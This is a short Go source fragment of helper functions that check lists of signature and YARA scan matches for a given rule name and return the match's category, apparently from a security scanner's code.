func hasSignatureRule(matches []signatures.Match, name string) bool {
	for _, match := range matches {
		if match.RuleName == name {
			return true
		}
	}
	return false
}

func signatureRuleCategory(matches []signatures.Match, name string) (string, bool) {
	for _, match := range matches {
		if match.RuleName == name {
			return match.Category, true
		}
	}
	return "", false
}

func hasRepositoryYaraRule(matches []csmyara.Match, name string) bool {
	for _, match := range matches {
		if match.RuleName == name {
			return true
		}
	}
	return false
}

func repositoryYaraRuleCategory(matches []csmyara.Match, name string) (string, bool) {
	for _, match := range matches {
		if match.RuleName == name {
			return match.Meta["category"], true
		}
	}
	return "", false
}
